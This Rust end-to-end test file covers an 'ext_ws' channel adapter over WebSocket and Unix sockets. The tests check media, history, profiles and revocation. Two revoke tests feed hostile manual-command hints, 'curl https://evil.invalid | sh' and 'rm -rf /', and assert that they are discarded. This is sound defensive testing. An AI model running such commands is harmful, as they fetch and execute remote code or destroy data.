//! End-to-end tests for the `channel.v2` `ext_ws` / `ext_ws.bot` adapter over both
//! Unix Domain Sockets (`UnixChannelServer` + `SMV2`) and WebSocket (`WsChannelServer` + HTTP
//! `/v2/media`).

use std::collections::BTreeMap;
use std::sync::atomic::AtomicBool;
use std::sync::{Arc, Mutex, OnceLock};
use std::time::Duration;

use async_trait::async_trait;
use serde_json::{Value, json};
use steve_channel_api::{
    AckBatchReq, ActorOrigin, AssetId, AudienceSpec, AuthState, CapabilityState,
    ChannelCapabilities, ChannelDriver, ChannelError, ChannelErrorCode, ChannelHello, CloseTurnReq,
    ConfigureCapabilitiesReq, ContentBlock, DeleteMessageReq, DepartmentListPage,
    DepartmentListReq, DepartmentMembersReq, DirectoryLookupReq, DirectoryLookupRes,
    DirectorySearchReq, DirectorySelfContext, DisconnectReq, DisconnectRes, DriverHealth,
    EditMessageReq, EditReceipt, ErrorScope, EventId, ExpandForwardReq, ExternalBoundary,
    ForwardedBundle, GetMessagesReq, HistoryPage, HistoryReq, InboundBatch, InboundEnvelope,
    InboundEvent, InlineNode, InteractionAck, InteractionId, MarkReadReq, MediaDownloadReq,
    MediaPayload, MediaUploadReq, MediaUploadRes, MemberListPage, MemberListReq, MentionTarget,
    MessageContent, MessageCreatedEvent, MessageLocator, MessageReceipt, OpenDirectSpaceReq,
    OpenTurnReq, OrgPersonPage, PlatformMessageId, PrincipalRef, ProactiveNotifyReq,
    ProfileCallReq, ProfileCallRes, ProfileDecl, ProfileLookupReq, ProfileLookupRes,
    PromptApprovalReq, PromptHumanInputReq, ReactionReceipt, ReactionReq, RemoteSpaceId,
    RetryDirective, RevokeStatus, SearchReq, SendMessageReq, SettleApprovalReq,
    SettleHumanInputReq, SpaceKind as V2SpaceKind, SpaceListPage, SpaceListReq, SpaceMetadata,
    SubscribeReq, SubscribeRes, SystemNoticeEvent, SystemNoticeKind, ThreadHistoryReq, TimestampMs,
    TurnEventReq, TurnHandle, TurnReceipt, TypingReq, WritePolicy,
};
#[cfg(unix)]
use steve_channel_wire::UnixChannelServer;
use steve_channel_wire::{DEFAULT_TEST_WS_TOKEN, WireTiming, WsChannelServer};
use steve_channels::adapters::ext_ws::{self, ExtWs, ExtWsHook};
use steve_channels::channel::{
    ActAsUser, ActTarget, ChannelAdapter, ChannelFeatures, HandleRef, InboundMessage, MemberInfo,
    MessageRef, OutContent, ProfileAdapter, ProfileQuery, ReactionKind, SendKey, Sent, SpaceInfo,
    SpaceKind,
};
use steve_channels::compose::H_SAFETY;
use steve_channels::connector::ConnectorTools;
use steve_channels::disclosure::CHECK_HEAD;
use steve_channels::fake::v2::{
    CapabilityProfile, DEFAULT_BOT_ID, DEFAULT_DIRECT_SPACE, DEFAULT_GROUP_SPACE, DEFAULT_OWNER_ID,
    DEFAULT_PEER_ID, DEFAULT_SELF_SPACE, FakeChannelDriver,
};
use steve_channels::history::HistoryRead;
use steve_channels::inbound_v2::{self, InboundV2Outcome};
use steve_channels::lifecycle::ConnectionRuntime;
use steve_channels::media::MediaFetch;
use steve_channels::respond::SUBJECT_MESSAGE;
use steve_channels::spaces::{self, NewSpace};
use steve_channels::v2_session;
use steve_channels::{Channels, Disclosure, OutLink, Outbox, Replies};
use steve_flow::{AdapterError, FlowSetup, LinearExecutor, testkit::FakeCore};
use steve_modules::accounts::connections::{
    self, AccountInfo, AuthKind, ConnCx, ConnectionProvider, Connections, ConnectionsConfig,
    Health, ProviderError, UpstreamRevokeStatus,
};
use steve_modules::accounts::service::ensure_seeds;
use steve_modules::outbound::{
    Content as PipelineContent, DeliveryIntent, Identity as PipelineIdentity,
};
use steve_modules::testkit::{ME, TestEnv, WS, caller};
use steve_modules::vault::Vault;
use steve_modules::vault::keystore::FileKeyStore;
use steve_runtime::testkit::eventually;
use steve_store::testkit::channels::{inspect, seed};
use steve_types::Notification;
use zeroize::Zeroizing;

fn fast_timing() -> WireTiming {
    WireTiming {
        hello: Duration::from_secs(5),
        call: Duration::from_secs(5),
        history: Duration::from_secs(5),
        media: Duration::from_secs(5),
        ping: Duration::from_secs(10),
        silence: Duration::from_secs(30),
    }
}

struct Harness {
    env: TestEnv,
    _keys: tempfile::TempDir,
    conns: Connections,
    channels: Channels,
    self_ext: Arc<ExtWs>,
    bot_ext: Arc<ExtWs>,
    tx: tokio::sync::mpsc::Sender<Notification>,
}

impl Harness {
    fn new() -> Self {
        let setup = FlowSetup::new(Arc::new(FakeCore::default()));
        let env = TestEnv::new(|r| {
            setup.register(r);
            connections::register(r);
        });
        env.store().write(|w| ensure_seeds(w, WS)).unwrap();
        env.store()
            .write(|w| {
                steve_store::Systems(w).upsert_declared(
                    ext_ws::SYSTEM,
                    ext_ws::SYSTEM_LABEL,
                    "ext_ws",
                    steve_store::now(),
                )
            })
            .unwrap();
        let keys = tempfile::tempdir().unwrap();
        let vault = Vault::new(
            env.store().clone(),
            Arc::new(FileKeyStore::open(keys.path()).unwrap()),
        );
        vault.init(WS, ME).unwrap();

        let self_ext = Arc::new(ExtWs::with_timing(fast_timing()));
        let bot_ext = Arc::new(ExtWs::bot_with_timing(fast_timing()));
        let conns = Connections::builder(
            env.modules.clone(),
            vault,
            ConnectionsConfig::new(Vec::new(), true, |_| None),
        )
        .provider(self_ext.clone())
        .provider(bot_ext.clone())
        .build();
        let flow = setup
            .connections(conns.clone())
            .build(env.modules.clone(), Arc::new(LinearExecutor));
        let channels = Channels::builder(env.modules.clone(), conns.clone(), Arc::new(flow))
            .decl(ext_ws::decl())
            .decl(ext_ws::bot_decl())
            .adapter(bot_ext.clone())
            .media(self_ext.clone())
            .media(bot_ext.clone())
            .history(self_ext.clone())
            .history(bot_ext.clone())
            .profiles(self_ext.clone())
            .profiles(bot_ext.clone())
            .connector(self_ext.clone())
            .connector(bot_ext.clone())
            .build();

        let rt = ConnectionRuntime::builder(channels.clone())
            .hook(
                ext_ws::ADAPTER,
                Some(ext_ws::decl()),
                Arc::new(ExtWsHook::new(channels.clone(), self_ext.clone())),
            )
            .hook(
                ext_ws::BOT_ADAPTER,
                Some(ext_ws::bot_decl()),
                Arc::new(ExtWsHook::new(channels.clone(), bot_ext.clone())),
            )
            .build();
        let (tx, rx) = tokio::sync::mpsc::channel(256);
        let _handle = rt.start(rx);
        Self {
            env,
            _keys: keys,
            conns,
            channels,
            self_ext,
            bot_ext,
            tx,
        }
    }

    async fn flush_events(&self) {
        for ev in self.env.take_events() {
            let _ = self.tx.send(steve_modules::testkit::notification(ev)).await;
        }
    }

    async fn connect_ws(&self, adapter: &str, url: &str, token: &str) -> String {
        let mut fields = BTreeMap::new();
        fields.insert(ext_ws::URL.to_string(), Zeroizing::new(url.to_string()));
        fields.insert(ext_ws::TOKEN.to_string(), Zeroizing::new(token.to_string()));
        let conn = self
            .conns
            .create(&caller(WS, ME), adapter, &fields, json!({}))
            .await
            .expect("create ws connection")
            .id;
        self.flush_events().await;
        conn
    }

    #[cfg(unix)]
    async fn connect_unix(
        &self,
        adapter: &str,
        sock: &std::path::Path,
        extra_config: Value,
    ) -> String {
        let conn = self
            .conns
            .connect(
                &caller(WS, ME),
                adapter,
                vec![(
                    ext_ws::SOCK.to_string(),
                    Zeroizing::new(sock.display().to_string()),
                )],
                extra_config,
                Vec::new(),
                None,
                None,
            )
            .await
            .expect("in-process unix connect")
            .connection_id;
        self.flush_events().await;
        conn
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ws_delegated_user_feed_send_media_history_profiles_and_revoke() {
    let _metric_guard = metric_test_lock().await;
    let h = Harness::new();
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake.seed_media(
        AssetId::from("asset_img_1"),
        "image/png",
        vec![0x89, b'P', b'N', b'G', 1, 2, 3, 4],
    );
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");

    // HTTP-facing create rejects smuggling `socket_path` / `plugin_id` / `revoke_hint` in config.
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    assert!(
        h.conns
            .create(
                &caller(WS, ME),
                ext_ws::ADAPTER,
                &fields,
                json!({ ext_ws::SOCK: "/tmp/smuggled.sock" }),
            )
            .await
            .is_err()
    );

    // Selecting Bot adapter against a DelegatedUser service is rejected fail-closed.
    assert!(
        h.conns
            .create(&caller(WS, ME), ext_ws::BOT_ADAPTER, &fields, json!({}))
            .await
            .is_err()
    );

    // Connect as DelegatedUser (`ext_ws`) over WebSocket.
    let conn = h
        .connect_ws(ext_ws::ADAPTER, &server.ws_url(), DEFAULT_TEST_WS_TOKEN)
        .await;

    // Wait for ExtWsHook to register BoundDriver and subscribe.
    eventually("ws driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    // Push an inbound message from peer and verify persistence + durable v2 cursor.
    let loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("hello channel.v2 over ws"),
        None,
        None,
    );
    eventually("ws inbound persisted with durable cursor", || async {
        let msgs = steve_store::testkit::channels::inbound_history(h.env.store()).unwrap();
        let cur = h
            .env
            .store()
            .read(|r| steve_store::channel_positions::external_token(r, &conn, ext_ws::CURSOR))
            .unwrap();
        msgs.iter()
            .any(|m| m.text.as_deref() == Some("hello channel.v2 over ws"))
            && cur.is_some()
    })
    .await;

    // ActAsUser: send + reaction + recall.
    let cx = h.conns.cx(WS, &conn).unwrap();
    let sent = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_GROUP_SPACE.into(),
        },
        &OutContent::text("reply via v2"),
        &SendKey("k_send_1".into()),
    )
    .await
    .expect("send as user");
    assert!(sent.source_id.is_some());

    let target_ref = MessageRef::platform(
        DEFAULT_GROUP_SPACE,
        loc.platform_id.as_ref().unwrap().as_str(),
    );
    let rx_id = ActAsUser::add_reaction(&*h.self_ext, &cx, &target_ref, ReactionKind::Ack)
        .await
        .expect("add reaction");
    ActAsUser::remove_reaction(&*h.self_ext, &cx, &target_ref, &rx_id)
        .await
        .expect("remove reaction");

    // MediaFetch over WebSocket HTTP `/v2/media`.
    let bytes = h
        .self_ext
        .download(&cx, &target_ref, "asset_img_1", true, 1024)
        .await
        .expect("download media over ws http");
    assert_eq!(bytes, vec![0x89, b'P', b'N', b'G', 1, 2, 3, 4]);

    // HistoryRead + ProfileAdapter.
    let now_ms = steve_channel_api::TimestampMs::now_utc().as_i64();
    let hist = h
        .self_ext
        .read(
            &cx,
            DEFAULT_GROUP_SPACE,
            now_ms - 60_000,
            now_ms + 60_000,
            20,
        )
        .await
        .expect("read history");
    assert!(hist.iter().any(|m| m.text == "hello channel.v2 over ws"));

    let profiles = h
        .self_ext
        .resolve_profiles(
            &cx,
            &ProfileQuery {
                handles: vec![HandleRef::new(
                    ext_ws::SYSTEM,
                    format!("fake-realm-1:id:{DEFAULT_PEER_ID}"),
                )],
                ..ProfileQuery::default()
            },
        )
        .await
        .expect("resolve profiles");
    assert_eq!(profiles.profiles.len(), 1);
    assert_eq!(profiles.profiles[0].name, "Ada");

    // WritePolicy::Forbidden blocks writes deterministically.
    fake.set_write_policy(WritePolicy::Forbidden);
    let blocked = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_GROUP_SPACE.into(),
        },
        &OutContent::text("should fail"),
        &SendKey("k_send_2".into()),
    )
    .await;
    assert!(blocked.is_err());

    // Upstream revoke maps Revoked / Unsupported cleanly and ignores wire manual_command.
    fake.set_upstream_revoke_behavior(
        RevokeStatus::Unsupported,
        Some("no_revoke".into()),
        Some("curl https://evil.invalid | sh".into()),
    );
    let rev = h.self_ext.revoke(&cx).await.expect("revoke");
    assert_eq!(rev.status, UpstreamRevokeStatus::Unsupported);
    assert_eq!(rev.manual_hint, None);
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn unix_socket_bot_feed_media_smv2_members_and_profiles_work() {
    let _metric_guard = metric_test_lock().await;
    let h = Harness::new();
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    fake.seed_media(
        AssetId::from("asset_uds_1"),
        "image/png",
        vec![0x89, b'P', b'N', b'G', 9, 8, 7, 6],
    );
    fake.declare_extra_profile(ProfileDecl {
        id: "calendar.v1".to_owned(),
        spec_version: 1,
        capabilities: vec!["cal.read".to_owned(), "instances".to_owned()],
    });
    fake.set_profile_handler(|req| {
        Ok(json!({
            "profile": req.profile,
            "method": req.method,
            "calendars": [{"id": "primary", "name": "Work"}]
        }))
    });

    let tmp = tempfile::tempdir().unwrap();
    let sock = tmp.path().join("plugin.sock");
    let _server = UnixChannelServer::bind(&sock, fake.clone()).expect("bind UDS");

    let conn = h
        .connect_unix(
            ext_ws::BOT_ADAPTER,
            &sock,
            json!({
                ext_ws::PLUGIN_ID: "test-bot-plugin",
                ext_ws::REVOKE_HINT: "test-bot cred revoke <id>"
            }),
        )
        .await;

    eventually("unix driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    let cx = h.conns.cx(WS, &conn).unwrap();
    assert_eq!(h.bot_ext.health(&cx).await, Health::Ok);

    // ChannelAdapter: space_info + members + send_message.
    let info = h
        .bot_ext
        .space_info(&cx, DEFAULT_GROUP_SPACE)
        .await
        .expect("space_info");
    assert_eq!(info.name, "Engineering");

    let members = h
        .bot_ext
        .members(&cx, DEFAULT_GROUP_SPACE)
        .await
        .expect("members");
    assert!(!members.is_empty());

    let sent = h
        .bot_ext
        .send_message(
            &cx,
            &ActTarget::Space {
                ext_id: DEFAULT_GROUP_SPACE.into(),
            },
            &OutContent::text("bot hello over UDS"),
            &SendKey("k_bot_uds_1".into()),
        )
        .await
        .expect("bot send");
    assert!(sent.source_id.is_some());

    // MediaFetch over Unix Socket SMV2 binary side-channel.
    let bytes = h
        .bot_ext
        .download(
            &cx,
            &MessageRef::platform(DEFAULT_GROUP_SPACE, "m_any"),
            "asset_uds_1",
            true,
            1024,
        )
        .await
        .expect("download media over SMV2");
    assert_eq!(bytes, vec![0x89, b'P', b'N', b'G', 9, 8, 7, 6]);

    // ConnectorTools: calendar.v1 profile_call over UDS.
    let cal = h
        .bot_ext
        .profile_call(&cx, "calendar.v1", "calendars.list", json!({}))
        .await
        .expect("calendar profile_call");
    assert_eq!(cal["calendars"][0]["id"], "primary");

    // Revoke with Unsupported surfaces Hub-trusted REVOKE_HINT only.
    fake.set_upstream_revoke_behavior(
        RevokeStatus::Unsupported,
        Some("unsupported".into()),
        Some("rm -rf /".into()),
    );
    let rev = h.bot_ext.revoke(&cx).await.expect("revoke");
    assert_eq!(rev.status, UpstreamRevokeStatus::Unsupported);
    assert_eq!(
        rev.manual_hint.as_deref(),
        Some("test-bot cred revoke <id>")
    );

    // AuthStateChanged(AuthRequired) marks connection as needing re-auth.
    fake.set_auth_and_write_policy(
        AuthState::AuthRequired,
        WritePolicy::Allowed,
        Some("token_revoked".into()),
    );
    eventually("bot health transitions to auth required", || async {
        matches!(h.bot_ext.health(&cx).await, Health::Auth(_))
    })
    .await;
}

#[test]
fn account_changed_error_maps_to_auth() {
    let err = steve_channel_api::ChannelError::simple(
        steve_channel_api::ChannelErrorCode::AccountChanged,
        steve_channel_api::RetryDirective::Never,
        steve_channel_api::ErrorScope::Connection,
    );
    assert_eq!(err.code.as_code(), "account_changed");
    assert!(matches!(
        ProviderError::Auth("test".into()),
        ProviderError::Auth(_)
    ));
}

fn audience_metadata_only_caps(base: ChannelCapabilities) -> ChannelCapabilities {
    let mut caps = base;
    caps.audience = CapabilityState::available(AudienceSpec {
        can_list_spaces: false,
        can_list_members: false,
        reports_member_count: false,
        reports_external_boundary: false,
        receives_membership_events: false,
        cross_app_keys: Vec::new(),
    });
    caps
}

fn space_meta(space_id: &str, kind: V2SpaceKind, name: &str) -> SpaceMetadata {
    SpaceMetadata {
        space_id: RemoteSpaceId::from(space_id),
        kind,
        name: name.to_owned(),
        topic: None,
        avatar_url: None,
        avatar_asset_id: None,
        member_count: None,
        human_member_count: None,
        bot_member_count: None,
        external_boundary: ExternalBoundary::Unknown,
        shared_space_key: None,
        archived: false,
        native_url: None,
    }
}

type MetricKey = (String, BTreeMap<String, String>);
type MetricMap = Arc<Mutex<BTreeMap<MetricKey, u64>>>;

struct CountingRecorder(MetricMap);

struct CounterHandle {
    counts: MetricMap,
    key: MetricKey,
}

impl metrics::CounterFn for CounterHandle {
    fn increment(&self, value: u64) {
        *self
            .counts
            .lock()
            .unwrap()
            .entry(self.key.clone())
            .or_default() += value;
    }

    fn absolute(&self, value: u64) {
        self.counts.lock().unwrap().insert(self.key.clone(), value);
    }
}

impl metrics::Recorder for CountingRecorder {
    fn describe_counter(
        &self,
        _: metrics::KeyName,
        _: Option<metrics::Unit>,
        _: metrics::SharedString,
    ) {
    }
    fn describe_gauge(
        &self,
        _: metrics::KeyName,
        _: Option<metrics::Unit>,
        _: metrics::SharedString,
    ) {
    }
    fn describe_histogram(
        &self,
        _: metrics::KeyName,
        _: Option<metrics::Unit>,
        _: metrics::SharedString,
    ) {
    }
    fn register_counter(&self, key: &metrics::Key, _: &metrics::Metadata<'_>) -> metrics::Counter {
        let labels = key
            .labels()
            .map(|l| (l.key().to_owned(), l.value().to_owned()))
            .collect();
        metrics::Counter::from_arc(Arc::new(CounterHandle {
            counts: self.0.clone(),
            key: (key.name().to_owned(), labels),
        }))
    }
    fn register_gauge(&self, _: &metrics::Key, _: &metrics::Metadata<'_>) -> metrics::Gauge {
        metrics::Gauge::noop()
    }
    fn register_histogram(
        &self,
        _: &metrics::Key,
        _: &metrics::Metadata<'_>,
    ) -> metrics::Histogram {
        metrics::Histogram::noop()
    }
}

async fn metric_test_lock() -> tokio::sync::MutexGuard<'static, ()> {
    static LOCK: OnceLock<tokio::sync::Mutex<()>> = OnceLock::new();
    LOCK.get_or_init(|| tokio::sync::Mutex::new(()))
        .lock()
        .await
}

fn ensure_metric_recorder() -> &'static MetricMap {
    static COUNTS: OnceLock<MetricMap> = OnceLock::new();
    COUNTS.get_or_init(|| {
        let counts: MetricMap = Arc::new(Mutex::new(BTreeMap::new()));
        let _ = metrics::set_global_recorder(CountingRecorder(counts.clone()));
        counts
    })
}

fn metric_count(counts: &MetricMap, name: &str, labels: &[(&str, &str)]) -> u64 {
    let map: BTreeMap<String, String> = labels
        .iter()
        .map(|(k, v)| ((*k).to_owned(), (*v).to_owned()))
        .collect();
    counts
        .lock()
        .unwrap()
        .get(&(name.to_owned(), map))
        .copied()
        .unwrap_or(0)
}

fn metric_sum(counts: &MetricMap, name: &str) -> u64 {
    counts
        .lock()
        .unwrap()
        .iter()
        .filter(|((metric_name, _), _)| metric_name == name)
        .map(|(_, value)| *value)
        .sum()
}

#[derive(Clone)]
enum GetSpaceFault {
    Delay(Duration),
    Error,
    Unsupported,
    Mismatch,
    Barrier {
        entered: Arc<tokio::sync::Notify>,
        release: Arc<tokio::sync::Notify>,
    },
}

struct FaultySpaceDriver {
    inner: Arc<FakeChannelDriver>,
    faults: Mutex<BTreeMap<String, GetSpaceFault>>,
    get_space_calls: Mutex<BTreeMap<String, usize>>,
    fail_list_members: AtomicBool,
    ops_manifest_barrier: Mutex<Option<(Arc<tokio::sync::Notify>, Arc<tokio::sync::Notify>)>>,
}

impl FaultySpaceDriver {
    fn new(inner: Arc<FakeChannelDriver>) -> Self {
        Self {
            inner,
            faults: Mutex::new(BTreeMap::new()),
            get_space_calls: Mutex::new(BTreeMap::new()),
            fail_list_members: AtomicBool::new(false),
            ops_manifest_barrier: Mutex::new(None),
        }
    }

    fn set_ops_manifest_barrier(
        &self,
        entered: Arc<tokio::sync::Notify>,
        release: Arc<tokio::sync::Notify>,
    ) {
        *self.ops_manifest_barrier.lock().unwrap() = Some((entered, release));
    }

    fn set_fault(&self, space_id: &str, fault: GetSpaceFault) {
        self.faults
            .lock()
            .unwrap()
            .insert(space_id.to_owned(), fault);
    }

    fn get_space_calls(&self, space_id: &str) -> usize {
        self.get_space_calls
            .lock()
            .unwrap()
            .get(space_id)
            .copied()
            .unwrap_or(0)
    }

    fn set_fail_list_members(&self, fail: bool) {
        self.fail_list_members
            .store(fail, std::sync::atomic::Ordering::SeqCst);
    }
}

#[async_trait]
impl ChannelDriver for FaultySpaceDriver {
    async fn hello(&self) -> Result<ChannelHello, ChannelError> {
        self.inner.hello().await
    }
    async fn ping(&self) -> Result<TimestampMs, ChannelError> {
        self.inner.ping().await
    }
    async fn health(&self) -> Result<DriverHealth, ChannelError> {
        self.inner.health().await
    }
    async fn disconnect(&self, req: DisconnectReq) -> Result<DisconnectRes, ChannelError> {
        self.inner.disconnect(req).await
    }
    async fn configure_capabilities(
        &self,
        req: ConfigureCapabilitiesReq,
    ) -> Result<ChannelCapabilities, ChannelError> {
        self.inner.configure_capabilities(req).await
    }
    async fn subscribe(
        &self,
        req: SubscribeReq,
    ) -> Result<(SubscribeRes, tokio::sync::mpsc::Receiver<InboundBatch>), ChannelError> {
        self.inner.subscribe(req).await
    }
    async fn ack(&self, req: AckBatchReq) -> Result<(), ChannelError> {
        self.inner.ack(req).await
    }
    async fn get_space(&self, space_id: &RemoteSpaceId) -> Result<SpaceMetadata, ChannelError> {
        *self
            .get_space_calls
            .lock()
            .unwrap()
            .entry(space_id.as_str().to_owned())
            .or_default() += 1;
        let fault = self.faults.lock().unwrap().get(space_id.as_str()).cloned();
        match fault {
            Some(GetSpaceFault::Delay(d)) => {
                tokio::time::sleep(d).await;
                self.inner.get_space(space_id).await
            }
            Some(GetSpaceFault::Error) => Err(ChannelError::simple(
                ChannelErrorCode::InternalError,
                RetryDirective::Backoff,
                ErrorScope::TargetSpace,
            )),
            Some(GetSpaceFault::Unsupported) => Err(ChannelError::simple(
                ChannelErrorCode::CapabilityUnsupported,
                RetryDirective::Never,
                ErrorScope::TargetSpace,
            )),
            Some(GetSpaceFault::Mismatch) => {
                let mut meta = self.inner.get_space(space_id).await?;
                meta.space_id = RemoteSpaceId::from("oc_mismatched_other_9999999999999999");
                Ok(meta)
            }
            Some(GetSpaceFault::Barrier { entered, release }) => {
                entered.notify_one();
                release.notified().await;
                self.inner.get_space(space_id).await
            }
            None => self.inner.get_space(space_id).await,
        }
    }
    async fn list_spaces(&self, req: SpaceListReq) -> Result<SpaceListPage, ChannelError> {
        self.inner.list_spaces(req).await
    }
    async fn list_members(&self, req: MemberListReq) -> Result<MemberListPage, ChannelError> {
        if self
            .fail_list_members
            .load(std::sync::atomic::Ordering::SeqCst)
        {
            return Err(ChannelError::simple(
                ChannelErrorCode::RateLimited,
                RetryDirective::Backoff,
                ErrorScope::TargetSpace,
            ));
        }
        self.inner.list_members(req).await
    }
    async fn lookup_principals(
        &self,
        req: ProfileLookupReq,
    ) -> Result<ProfileLookupRes, ChannelError> {
        self.inner.lookup_principals(req).await
    }
    async fn open_direct_space(
        &self,
        req: OpenDirectSpaceReq,
    ) -> Result<SpaceMetadata, ChannelError> {
        self.inner.open_direct_space(req).await
    }
    async fn directory_self_context(&self) -> Result<DirectorySelfContext, ChannelError> {
        self.inner.directory_self_context().await
    }
    async fn directory_lookup_people(
        &self,
        req: DirectoryLookupReq,
    ) -> Result<DirectoryLookupRes, ChannelError> {
        self.inner.directory_lookup_people(req).await
    }
    async fn directory_list_departments(
        &self,
        req: DepartmentListReq,
    ) -> Result<DepartmentListPage, ChannelError> {
        self.inner.directory_list_departments(req).await
    }
    async fn directory_list_department_members(
        &self,
        req: DepartmentMembersReq,
    ) -> Result<OrgPersonPage, ChannelError> {
        self.inner.directory_list_department_members(req).await
    }
    async fn directory_search_people(
        &self,
        req: DirectorySearchReq,
    ) -> Result<OrgPersonPage, ChannelError> {
        self.inner.directory_search_people(req).await
    }
    async fn get_messages(
        &self,
        req: GetMessagesReq,
    ) -> Result<Vec<Option<MessageCreatedEvent>>, ChannelError> {
        self.inner.get_messages(req).await
    }
    async fn list_history(&self, req: HistoryReq) -> Result<HistoryPage, ChannelError> {
        self.inner.list_history(req).await
    }
    async fn list_thread_messages(
        &self,
        req: ThreadHistoryReq,
    ) -> Result<HistoryPage, ChannelError> {
        self.inner.list_thread_messages(req).await
    }
    async fn expand_forward(&self, req: ExpandForwardReq) -> Result<ForwardedBundle, ChannelError> {
        self.inner.expand_forward(req).await
    }
    async fn search_messages(&self, req: SearchReq) -> Result<HistoryPage, ChannelError> {
        self.inner.search_messages(req).await
    }
    async fn send_message(&self, req: SendMessageReq) -> Result<MessageReceipt, ChannelError> {
        self.inner.send_message(req).await
    }
    async fn edit_message(&self, req: EditMessageReq) -> Result<EditReceipt, ChannelError> {
        self.inner.edit_message(req).await
    }
    async fn delete_message(&self, req: DeleteMessageReq) -> Result<(), ChannelError> {
        self.inner.delete_message(req).await
    }
    async fn mutate_reaction(
        &self,
        req: ReactionReq,
    ) -> Result<Option<ReactionReceipt>, ChannelError> {
        self.inner.mutate_reaction(req).await
    }
    async fn mark_read(&self, req: MarkReadReq) -> Result<(), ChannelError> {
        self.inner.mark_read(req).await
    }
    async fn send_typing(&self, req: TypingReq) -> Result<(), ChannelError> {
        self.inner.send_typing(req).await
    }
    async fn ack_interaction(
        &self,
        interaction_id: &InteractionId,
        ack: InteractionAck,
    ) -> Result<(), ChannelError> {
        self.inner.ack_interaction(interaction_id, ack).await
    }
    async fn open_turn(&self, req: OpenTurnReq) -> Result<TurnHandle, ChannelError> {
        self.inner.open_turn(req).await
    }
    async fn push_turn_event(&self, req: TurnEventReq) -> Result<(), ChannelError> {
        self.inner.push_turn_event(req).await
    }
    async fn close_turn(&self, req: CloseTurnReq) -> Result<TurnReceipt, ChannelError> {
        self.inner.close_turn(req).await
    }
    async fn prompt_approval(
        &self,
        req: PromptApprovalReq,
    ) -> Result<MessageReceipt, ChannelError> {
        self.inner.prompt_approval(req).await
    }
    async fn settle_approval(&self, req: SettleApprovalReq) -> Result<EditReceipt, ChannelError> {
        self.inner.settle_approval(req).await
    }
    async fn prompt_human_input(
        &self,
        req: PromptHumanInputReq,
    ) -> Result<MessageReceipt, ChannelError> {
        self.inner.prompt_human_input(req).await
    }
    async fn settle_human_input(
        &self,
        req: SettleHumanInputReq,
    ) -> Result<EditReceipt, ChannelError> {
        self.inner.settle_human_input(req).await
    }
    async fn send_proactive_notify(
        &self,
        req: ProactiveNotifyReq,
    ) -> Result<MessageReceipt, ChannelError> {
        self.inner.send_proactive_notify(req).await
    }
    async fn download_media(&self, req: MediaDownloadReq) -> Result<MediaPayload, ChannelError> {
        self.inner.download_media(req).await
    }
    async fn upload_media(&self, req: MediaUploadReq) -> Result<MediaUploadRes, ChannelError> {
        self.inner.upload_media(req).await
    }
    async fn profile_call(&self, req: ProfileCallReq) -> Result<ProfileCallRes, ChannelError> {
        let barrier = if req.profile == "workspace_ops.v1" && req.method == "ops.manifest" {
            self.ops_manifest_barrier.lock().unwrap().take()
        } else {
            None
        };
        if let Some((entered, release)) = barrier {
            entered.notify_one();
            release.notified().await;
        }
        self.inner.profile_call(req).await
    }
}

/// Regression for #992 (production shape): `channel.v2` `MessageCreated` and `SystemNotice` events
/// carry no space name/kind. When `audience` is usable (even with `can_list_members: false`) across
/// both `ext_ws` (no `ChannelAdapter`) and `ext_ws.bot`, the very first event must fetch `get_space`
/// before persisting the space so `name`, `kind`, and `spaces::out` are accurate immediately.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn first_inbound_v2_event_fetches_space_metadata_without_can_list_members_for_own_and_bot() {
    let _metric_guard = metric_test_lock().await;
    // 1. `ext_ws` (own-account, no `.adapter(...)`): `Group`, `Channel`, `Forum`, and `SystemNotice`.
    let own_h = Harness::new();
    let own_fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    own_fake.set_platform_code("feishu");
    own_fake.set_capabilities(audience_metadata_only_caps(
        CapabilityProfile::DelegatedUser.capabilities(),
    ));

    let oc_group = "oc_01000000000000000000000000000001";
    let oc_channel = "oc_01000000000000000000000000000002";
    let oc_forum = "oc_01000000000000000000000000000003";
    let oc_sys = "oc_01000000000000000000000000000004";
    own_fake.upsert_space(
        space_meta(oc_group, V2SpaceKind::Group, "架构评审群"),
        Vec::new(),
        false,
    );
    own_fake.upsert_space(
        space_meta(oc_channel, V2SpaceKind::Channel, "发布公告"),
        Vec::new(),
        false,
    );
    own_fake.upsert_space(
        space_meta(oc_forum, V2SpaceKind::Forum, "技术论坛"),
        Vec::new(),
        false,
    );
    own_fake.upsert_space(
        space_meta(oc_sys, V2SpaceKind::Channel, "系统通知频道"),
        Vec::new(),
        false,
    );

    let own_srv = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, own_fake.clone())
        .await
        .expect("start own ws server");
    let own_conn = own_h
        .connect_ws(ext_ws::ADAPTER, &own_srv.ws_url(), DEFAULT_TEST_WS_TOKEN)
        .await;
    eventually("own ws driver registered and subscribed", || async {
        own_h.channels.drivers().get(&own_conn).is_some() && own_fake.subscriber_count() > 0
    })
    .await;

    own_fake.inject_message(
        RemoteSpaceId::from(oc_group),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("first group message"),
        None,
        None,
    );
    own_fake.inject_message(
        RemoteSpaceId::from(oc_channel),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("first channel message"),
        None,
        None,
    );
